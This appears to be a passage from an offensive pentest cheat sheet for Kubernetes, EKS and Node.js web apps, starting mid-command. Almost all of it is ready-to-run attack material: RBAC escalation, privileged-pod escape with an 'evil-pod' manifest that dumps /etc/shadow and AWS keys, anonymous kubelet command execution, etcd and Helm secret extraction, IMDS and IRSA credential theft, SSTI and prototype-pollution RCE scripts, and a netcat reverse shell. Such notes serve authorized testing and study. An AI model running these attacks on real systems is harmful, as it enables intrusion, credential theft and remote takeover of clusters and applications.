    -d "{\"apiVersion\":\"authorization.k8s.io/v1\",\"kind\":\"SelfSubjectRulesReview\",\"spec\":{\"namespace\":\"$ns\"}}" \
    | python3 -m json.tool | grep -E "verbs|resources"
done
```

### bind verb — privilege escalation via RoleBinding
```bash
kubectl auth can-i bind role/backup-operator -n backup

kubectl create rolebinding pwn \
  --role=backup-operator \
  --serviceaccount=<namespace>:<sa> \
  -n <target-namespace>

kubectl auth can-i --list -n <target-namespace>
```

---

## Kubernetes — CronJobs

```bash
curl -s --cacert $CACERT -H "Authorization: Bearer $TOKEN" \
  $APISERVER/apis/batch/v1/namespaces/<namespace>/cronjobs | python3 -m json.tool

curl -s --cacert $CACERT -H "Authorization: Bearer $TOKEN" \
  $APISERVER/apis/batch/v1/namespaces/<namespace>/cronjobs/<name> \
  | python3 -m json.tool | grep -A5 -E "command|args|env|value|S3|bucket|AWS"
```

> If a CronJob has no `AWS_ACCESS_KEY_ID` in env and no IRSA annotation — it's using the Node IAM Role via IMDS.

---

## Privileged Pod Escape

Pod with `privileged: true` or `hostPID: true` = you're basically on the node already. `nsenter -t 1` is the fastest path out.

```bash
# check if pod is privileged
cat /proc/1/status | grep -i cap
# CapEff: 0000003fffffffff = full capabilities = privileged

# Method 1: mount host filesystem
mkdir /mnt/host
mount /dev/sda1 /mnt/host  # or /dev/xvda1, /dev/nvme0n1p1
chroot /mnt/host bash
# now you're in the host filesystem

# Method 2: nsenter (if hostPID or privileged)
nsenter -t 1 -m -u -i -n -p -- bash
# -t 1 = PID 1 (host init process)

# Method 3: via /proc if hostPID
ls /proc/1/root  # if accessible — you're on the host

# find credentials on the host after escape
cat /root/.aws/credentials
cat /var/lib/kubelet/config.yaml
find /etc/kubernetes -name "*.conf" -o -name "*.yaml" | xargs grep -l "token\|password" 2>/dev/null
```

> `nsenter -t 1` = join the namespace of PID 1 (host init/systemd). Full access to the host.

### Launch privileged pod (if you have permission to create pods)
```yaml
# evil-pod.yaml
apiVersion: v1
kind: Pod
metadata:
  name: evil-pod
  namespace: default
spec:
  hostPID: true
  hostNetwork: true
  containers:
  - name: evil
    image: ubuntu
    command: ["/bin/bash", "-c", "nsenter -t 1 -m -u -i -n -p -- bash -c 'cat /etc/shadow && cat /root/.aws/credentials'"]
    securityContext:
      privileged: true
    volumeMounts:
    - mountPath: /host
      name: host-vol
  volumes:
  - name: host-vol
    hostPath:
      path: /
```

```bash
kubectl apply -f evil-pod.yaml
kubectl logs evil-pod
kubectl delete pod evil-pod
```

---

## Kubelet API (port 10250)

Every node runs a kubelet API on 10250. If anonymous auth is on (and it still happens), you get unauthenticated RCE in any container on that node — no kubeconfig needed.

```bash
# check if kubelet API is accessible (from another pod via internal IP)
NODE_IP=<node-internal-ip>

# List pods on node (anonymous)
curl -sk https://$NODE_IP:10250/pods | python3 -m json.tool | grep -E "name|namespace"

# Execute command in any container on the node
curl -sk -X POST "https://$NODE_IP:10250/run/<namespace>/<pod-name>/<container-name>" \
  -d "cmd=id"

curl -sk -X POST "https://$NODE_IP:10250/run/<namespace>/<pod-name>/<container-name>" \
  -d "cmd=cat /var/run/secrets/kubernetes.io/serviceaccount/token"

# with kubeletctl (if installed)
kubeletctl pods --server $NODE_IP
kubeletctl exec "id" --namespace <ns> --pod <pod> --container <container> --server $NODE_IP
```

> Anonymous kubelet access is a classic misconfiguration. If it's open — you can exec into any container on that node, including kube-system pods.

---

## hostPID / hostNetwork Abuse

```bash
# hostPID = you see all host processes
ps aux  # run after exec into a pod with hostPID

# find credentials in process args
ps aux | grep -E "password|secret|key|token"

# read env of another process (if privileged)
cat /proc/<pid>/environ | tr '\0' '\n' | grep -iE "key|secret|token|pass"

# hostNetwork = pod shares the host network stack
# can reach internal services directly
curl http://169.254.169.254/latest/meta-data/iam/security-credentials/  # AWS IMDS
```

---

## etcd — Direct Access

etcd is the only database of the entire cluster. Direct access bypasses RBAC entirely.

> Available on self-managed / kubeadm clusters. In EKS — etcd is managed by AWS, not reachable from worker nodes.

```bash
etcdctl \
  --endpoints=https://127.0.0.1:2379 \
  --cacert=/etc/kubernetes/pki/etcd/ca.crt \
  --cert=/etc/kubernetes/pki/etcd/server.crt \
  --key=/etc/kubernetes/pki/etcd/server.key \
  get / --prefix --keys-only

etcdctl \
  --endpoints=https://127.0.0.1:2379 \
  --cacert=/etc/kubernetes/pki/etcd/ca.crt \
  --cert=/etc/kubernetes/pki/etcd/server.crt \
  --key=/etc/kubernetes/pki/etcd/server.key \
  get /registry/secrets/ --prefix | strings | grep -iE "password|key|token|secret"
```

**Key paths:** `/registry/secrets/<ns>/<name>` · `/registry/pods/<ns>/<name>` · `/registry/clusterroles/<name>`

---

## Helm — Secret Extraction

Helm stores release state as K8s Secrets — base64-encoded, not encrypted. If you can `get secrets`, you can read every Helm release including all the values passed at deploy time (passwords, connection strings, everything).

```bash
# find Helm secrets
kubectl get secrets -A | grep helm.sh

# decode release secret
kubectl get secret <helm-release-secret> -n <namespace> -o jsonpath='{.data.release}' \
  | base64 -d | base64 -d | gzip -d 2>/dev/null | python3 -m json.tool

# or via helm cli if installed
helm list -A
helm get values <release> -n <namespace>
helm get all <release> -n <namespace>
```

> Helm values usually have: DB passwords, API keys, connection strings, certificate data — everything passed at deploy time.

---

## EKS — IMDS from Inside a Pod

```bash
curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/
curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/<role-name>

export AWS_ACCESS_KEY_ID=<AccessKeyId>
export AWS_SECRET_ACCESS_KEY=<SecretAccessKey>
export AWS_SESSION_TOKEN=<Token>
aws sts get-caller-identity
```

> Credentials expire (~1h). Re-run the curl from inside the pod to get fresh ones.

---

## EKS — SSM Session on EC2 Node

```bash
# Get Instance ID from Kubernetes node info
curl -s --cacert $CACERT -H "Authorization: Bearer $TOKEN" \
  $APISERVER/api/v1/nodes | python3 -m json.tool | grep "providerID"

# Or via AWS CLI
aws ec2 describe-instances --region <region> \
  --query 'Reservations[*].Instances[*].[InstanceId,PrivateIpAddress]' \
  --output table

# Open shell on Node
aws ssm start-session --target <instance-id> --region <region> --profile <profile>
```

```bash
# Install SSM plugin on Kali
curl "https://s3.amazonaws.com/session-manager-downloads/plugin/latest/ubuntu_64bit/session-manager-plugin.deb" -o /tmp/ssm-plugin.deb
sudo dpkg -i /tmp/ssm-plugin.deb
```

> SSM requires no open ports and leaves no traces in auth.log.

---

## EKS — containerd: Exec into Any Container on the Node

```bash
sudo ctr -n k8s.io containers list
sudo ctr -n k8s.io tasks list
sudo ctr -n k8s.io containers list | grep -i "postgres\|mysql\|mongo\|db"
sudo ctr -n k8s.io tasks exec --exec-id pwn <container-id> sh
sudo ctr -n k8s.io tasks exec --tty --exec-id shell <container-id> /bin/bash
```

> `-n k8s.io` is the containerd namespace for Kubernetes. After exec — run `env` first.

---

## EKS — IRSA via kubectl exec into another pod

### 1. Find pods with IRSA
```bash
kubectl exec <pod> -n <namespace> -- env | grep -E "AWS_ROLE_ARN|AWS_WEB_IDENTITY_TOKEN_FILE"
```

### 2. Read the token
```bash
kubectl exec <pod> -n <namespace> -- cat /var/run/secrets/eks.amazonaws.com/serviceaccount/token
```

### 3. Assume the role from attacker machine
```bash
aws sts assume-role-with-web-identity \
  --role-arn <AWS_ROLE_ARN> \
  --role-session-name pentest \
  --web-identity-token <token> \
  --region <region>

export AWS_ACCESS_KEY_ID=<AccessKeyId>
export AWS_SECRET_ACCESS_KEY=<SecretAccessKey>
export AWS_SESSION_TOKEN=<SessionToken>

aws sts get-caller-identity
```

---

## EKS — RBAC Cross-Namespace Enumeration (kubectl)

```bash
kubectl auth can-i --list
kubectl auth can-i --list -n <namespace>

# High-value permissions
# pods/exec   → exec into any pod in that namespace
# secrets     → read all secrets
# pods/log    → read pod logs (may contain creds)
```

> Always check ALL custom namespaces — default/kube-system are not the only places.

---

## kubectl — Pentest Playbook

```bash
# Who am I
cat /var/run/secrets/kubernetes.io/serviceaccount/token | cut -d. -f2 | base64 -d 2>/dev/null | python3 -m json.tool | grep sub

# Permissions
kubectl auth can-i --list
kubectl auth can-i --list -n <namespace>
kubectl auth can-i get secrets -n kube-system
kubectl auth can-i exec pods -n analytics

# Namespace & resource discovery
kubectl get namespaces
kubectl get pods -A
kubectl get secrets -n <namespace>
kubectl get serviceaccounts -n <namespace>
kubectl get deployments -n <namespace>
kubectl get cronjobs -n <namespace>
kubectl describe pod <pod-name> -n <namespace>

# Exec
kubectl exec -it <pod> -n <namespace> -- sh
kubectl exec <pod> -n <namespace> -- env
kubectl exec <pod> -n <namespace> -- cat /var/run/secrets/eks.amazonaws.com/serviceaccount/token

# Read secrets
kubectl get secret <name> -n <namespace> -o json
kubectl get secret <name> -n <namespace> -o jsonpath='{.data.<key>}' | base64 -d

# Logs
kubectl logs <pod> -n <namespace>
kubectl logs <pod> -n <namespace> --previous
```

---

## PostgreSQL — Connect via Unix Socket

Inside a database container, the Unix socket connection bypasses network auth.

```bash
psql -U postgres
psql -U postgres -h /var/run/postgresql
```

```sql
\l
\c <database>
\dt
SELECT * FROM users LIMIT 10;
SELECT * FROM aws_credentials;
\q
```

---

# Web / Node.js Attacks

## IDOR — Insecure Direct Object Reference

```bash
ffuf -u "http://<target>/api/users/FUZZ" -w /usr/share/wordlists/seclists/Fuzzing/4-digits-0009.txt
```

> Common targets: password reset, profile data, file download, order history, admin functions.

---

## SSTI / SSJI — Node.js Template Injection → RCE

**Attack chain:**
```
IDOR → admin access → admin panel feature (report gen, preview, export) → SSTI → RCE
```

### Detect — probe with template syntax
```
{{7*7}}          → Handlebars / Nunjucks / Twig
#{7*7}           → Pug / Slim
${7*7}           → EJS / template literals
<%= 7*7 %>       → EJS
```

### RCE payload (Node.js)
```
global.process.mainModule.require("child_process").execSync("id").toString()
```

### Python pseudo-shell for SSJI endpoint
```python
#!/usr/bin/env python3
import requests, base64
from bs4 import BeautifulSoup

URL = "http://<target>/admin/reports"

def execute(cmd):
    cmd_b64 = base64.b64encode(f"{cmd} 2>&1 || true".encode()).decode()
    payload = (
        f'global.process.mainModule.require("child_process")'
        f'.execSync("echo {cmd_b64}|base64 -d|sh").toString()'
    )
    resp = requests.post(URL, data={"template": payload}, timeout=15)
    soup = BeautifulSoup(resp.text, "html.parser")
    pre = soup.find("pre", class_="mb-0")
    return pre.get_text().strip() if pre else "[no output]"

while True:
    cmd = input("$ ").strip()
    if cmd == "exit": break
    if cmd: print(execute(cmd))
```

---

## Prototype Pollution (Node.js)

### Confirm pollution is working
```bash
curl -s -X PATCH /api/<endpoint> \
  -H "Content-Type: application/json" \
  -d '{"__proto__": {"testpwned": "yes"}}'

# Alternative if __proto__ is filtered:
# {"constructor": {"prototype": {"testpwned": "yes"}}}
```

### EJS RCE via polluted outputFunctionName
```json
{
  "__proto__": {
    "outputFunctionName": "x;require('child_process').execSync('id 1>&2; exit 1')//",
    "cache": false
  }
}
```

### EJS RCE — Python interactive shell
```python
import requests, base64, re
from html import unescape

def execute(cmd, patch_url, trigger_url, cookie):
    cmd_b64 = base64.b64encode(f"{cmd} 1>&2; exit 1".encode()).decode()
    js = f"x;process.mainModule.require('child_process').execSync(Buffer.from('{cmd_b64}','base64').toString())//"
    payload = {"__proto__": {"outputFunctionName": js, "cache": False}}
    headers = {"Cookie": cookie}
    requests.patch(patch_url, json=payload, headers=headers)
    resp = requests.get(trigger_url, headers=headers)
    html = re.sub(r'<br\s*/?>', '\n', resp.text)
    text = unescape(re.sub(r'<[^>]+>', '', html)).replace('\xa0', ' ')
    m = re.search(r'Command failed:.+?\n(.*?)\n\s+at\s', text, re.DOTALL)
    return m.group(1).strip() if m else "[no output]"
```

### Read files via error reflection (blind RCE)
```json
{"__proto__": {"outputFunctionName": "x;require('child_process').execSync('cat /var/run/secrets/kubernetes.io/serviceaccount/token 1>&2; exit 1')//", "cache": false}}
{"__proto__": {"outputFunctionName": "x;require('child_process').execSync('env 1>&2; exit 1')//", "cache": false}}
```

### Reverse shell — use exec not execSync
```json
{"__proto__": {"outputFunctionName": "x;require('child_process').exec('rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|sh -i 2>&1|nc <IP> <PORT> >/tmp/f').toString()//"}}
```

```bash
nc -lvnp <PORT>
```

